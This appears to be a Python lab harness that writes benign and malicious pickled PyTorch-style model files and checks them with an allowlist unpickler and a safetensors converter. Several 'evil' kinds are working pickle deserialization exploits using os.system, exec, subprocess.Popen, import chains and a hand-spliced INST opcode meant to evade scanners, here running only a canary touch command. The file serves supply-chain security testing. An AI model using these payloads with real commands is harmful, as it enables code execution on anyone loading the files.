"""Model files for the model-supply-chain labs (stdlib only).

A "model" here is what a PyTorch state dict looks like once you strip torch away: an
OrderedDict of tensor name -> (shape tuple, array.array) pickled to a file, or a torch-style
zip (archive/data.pkl + archive/version). Malicious ones run `touch /tmp/kl-canary-TAG` when
unpickled, so a check can prove nothing was ever loaded.

  python3 models.py make KIND OUT [TAG] [SEED]   write one model file
  python3 models.py kinds                        list the kinds (benign-* and evil-*)
  python3 models.py st-make OUT [SEED]           a valid safetensors file of the benign model
  python3 models.py st-compare ST PICKLE         exit 0 when safetensors file ST holds exactly the
                                                 tensors of PICKLE (read safely), with
                                                 __metadata__.source_sha256 = sha256(PICKLE)
"""
import array
import collections
import hashlib
import importlib
import io
import json
import os
import pickle
import random
import struct
import subprocess
import sys
import zipfile

ALLOWED = {("collections", "OrderedDict"), ("array", "array"), ("array", "_array_reconstructor")}


def state_dict(seed=7):
    r = random.Random(seed)
    sd = collections.OrderedDict()
    for name, shape in (("embed.weight", (4, 8)), ("layer0.weight", (8, 8)), ("layer0.bias", (8,)),
                        ("head.weight", (8, 4))):
        n = 1
        for d in shape:
            n *= d
        sd[name] = (shape, array.array("f", [round(r.uniform(-1, 1), 4) for _ in range(n)]))
    sd["position_ids"] = ((1, 16), array.array("i", range(16)))
    return sd


def canary(tag):
    return f"touch /tmp/kl-canary-{tag}"


# ---- payloads built with __reduce__ ----
class _System:
    def __init__(self, cmd):
        self.cmd = cmd

    def __reduce__(self):
        return os.system, (self.cmd,)


class _Exec:
    def __init__(self, cmd):
        self.cmd = cmd

    def __reduce__(self):
        return exec, (f"import os; os.system({self.cmd!r})",)


class _Popen:
    def __init__(self, cmd):
        self.cmd = cmd

    def __reduce__(self):
        return subprocess.Popen, (self.cmd.split(),)


class _Mod:
    def __reduce__(self):
        return importlib.import_module, ("os",)


class _Sys:
    def __call__(self, *a):
        pass

    def __reduce__(self):
        return getattr, (_Mod(), "system")


class _Chain:
    def __init__(self, cmd):
        self.cmd = cmd

    def __reduce__(self):
        return _Sys(), (self.cmd,)


def _evil_dict(payload, seed, extra=None):
    sd = state_dict(seed)
    if extra:
        sd.update(extra)
    sd["_metadata"] = payload
    return sd


def _zip(data_pkl):
    b = io.BytesIO()
    with zipfile.ZipFile(b, "w") as z:
        z.writestr("archive/data.pkl", data_pkl)
        z.writestr("archive/version", "3\n")
        z.writestr("archive/byteorder", "little")
    return b.getvalue()


def make(kind, tag="x", seed=7):
    c = canary(tag)
    if kind == "benign-p2":
        return pickle.dumps(state_dict(seed), protocol=2)
    if kind == "benign-p4":
        return pickle.dumps(state_dict(seed), protocol=4)
    if kind == "benign-p5":
        return pickle.dumps(state_dict(seed), protocol=5)
    if kind == "benign-zip":
        return _zip(pickle.dumps(state_dict(seed), protocol=2))
    if kind == "evil-system":            # GLOBAL posix system, protocol 2
        return pickle.dumps(_evil_dict(_System(c), seed), protocol=2)
    if kind == "evil-exec":              # STACK_GLOBAL builtins exec, protocol 4
        return pickle.dumps(_evil_dict(_Exec(c), seed), protocol=4)
    if kind == "evil-popen":             # STACK_GLOBAL subprocess Popen, protocol 5
        return pickle.dumps(_evil_dict(_Popen(c), seed), protocol=5)
    if kind == "evil-chain":             # getattr(importlib.import_module("os"), "system")(cmd)
        return pickle.dumps(_evil_dict(_Chain(c), seed), protocol=4)
    if kind == "evil-memo":              # the module name comes from the memo (BINGET), not inline
        return pickle.dumps(_evil_dict(_System(c), seed, {"platform": os.name, "posix": ((1,), array.array("f", [0.0]))}), protocol=4)
    if kind == "evil-inst":              # protocol 0 INST opcode: no REDUCE in sight
        body = pickle.dumps(state_dict(seed), protocol=0)
        assert body.endswith(b".")
        return b"(lp0\n" + body[:-1] + b"a(S'" + c.encode() + b"'\nios\nsystem\np1\na."
    if kind == "evil-zip":
        return _zip(pickle.dumps(_evil_dict(_System(c), seed), protocol=2))
    raise SystemExit(f"unknown kind {kind}")


KINDS = ["benign-p2", "benign-p4", "benign-p5", "benign-zip", "evil-system", "evil-exec", "evil-popen",
         "evil-chain", "evil-memo", "evil-inst", "evil-zip"]


# ---- reading safely (for the checks) ----
class _Safe(pickle.Unpickler):
    def find_class(self, module, name):
        if (module, name) in ALLOWED:
            return super().find_class(module, name)
        raise pickle.UnpicklingError(f"refused {module}.{name}")


def safe_load(path):
    data = open(path, "rb").read()
    if data[:2] == b"PK":
        with zipfile.ZipFile(io.BytesIO(data)) as z:
            data = z.read(next(n for n in z.namelist() if n.endswith("data.pkl")))
    return _Safe(io.BytesIO(data)).load()


DTYPES = {"F32": ("f", 4), "I32": ("i", 4), "F64": ("d", 8), "I64": ("q", 8)}


def read_safetensors(path):
    raw = open(path, "rb").read()
    (n,) = struct.unpack("<Q", raw[:8])
    header = json.loads(raw[8:8 + n])
    data = raw[8 + n:]
    meta = header.pop("__metadata__", {})
    out, spans = collections.OrderedDict(), []
    for name, h in header.items():
        code, size = DTYPES[h["dtype"]]
        b, e = h["data_offsets"]
        spans.append((b, e))
        a = array.array(code)
        a.frombytes(data[b:e])
        if sys.byteorder != "little":
            a.byteswap()
        out[name] = (tuple(h["shape"]), a)
    spans.sort()
    pos = 0
    for b, e in spans:
        if b != pos:
            raise ValueError(f"data_offsets leave a gap or overlap at byte {pos}")
        pos = e
    if pos != len(data):
        raise ValueError(f"{len(data) - pos} bytes after the last tensor")
    return out, meta, n


def write_safetensors(sd, path, meta=None):
    header, blobs, pos = {}, [], 0
    for name, (shape, arr) in sd.items():
        b = arr.tobytes()
        header[name] = {"dtype": {"f": "F32", "i": "I32", "d": "F64", "q": "I64"}[arr.typecode],
                        "shape": list(shape), "data_offsets": [pos, pos + len(b)]}
        blobs.append(b)
        pos += len(b)
    if meta:
        header["__metadata__"] = meta
    h = json.dumps(header, separators=(",", ":")).encode()
    h += b" " * (-len(h) % 8)
    with open(path, "wb") as f:
        f.write(struct.pack("<Q", len(h)) + h + b"".join(blobs))


def st_compare(st, pkl):
    want = safe_load(pkl)
    got, meta, n = read_safetensors(st)
    problems = []
    if n % 8:
        problems.append(f"header length {n} isn't a multiple of 8")
    if set(got) != set(want):
        problems.append(f"tensors {sorted(got)} != {sorted(want)}")
    for k in want:
        if k in got:
            ws, wa = want[k]
            gs, ga = got[k]
            if tuple(ws) != gs:
                problems.append(f"{k}: shape {gs} != {tuple(ws)}")
            if wa.typecode != ga.typecode or wa.tobytes() != ga.tobytes():
                problems.append(f"{k}: values or dtype differ")
    sha = hashlib.sha256(open(pkl, "rb").read()).hexdigest()
    if meta.get("source_sha256") != sha:
        problems.append(f"__metadata__.source_sha256 is {meta.get('source_sha256')!r}, want {sha}")
    return problems


if __name__ == "__main__":
    a = sys.argv[1:]
    if a and a[0] == "make":
        with open(a[2], "wb") as f:
            f.write(make(a[1], a[3] if len(a) > 3 else "x", int(a[4]) if len(a) > 4 else 7))
    elif a and a[0] == "st-make":
        write_safetensors(state_dict(int(a[2]) if len(a) > 2 else 7), a[1], {"format": "pt"})
    elif a and a[0] == "kinds":
        print("\n".join(KINDS))
    elif a and a[0] == "st-compare":
        try:
            p = st_compare(a[1], a[2])
        except Exception as e:  # noqa: BLE001
            p = [f"unreadable: {type(e).__name__}: {e}"]
        print("; ".join(p) if p else "ok")
        sys.exit(1 if p else 0)
    else:
        print(__doc__)
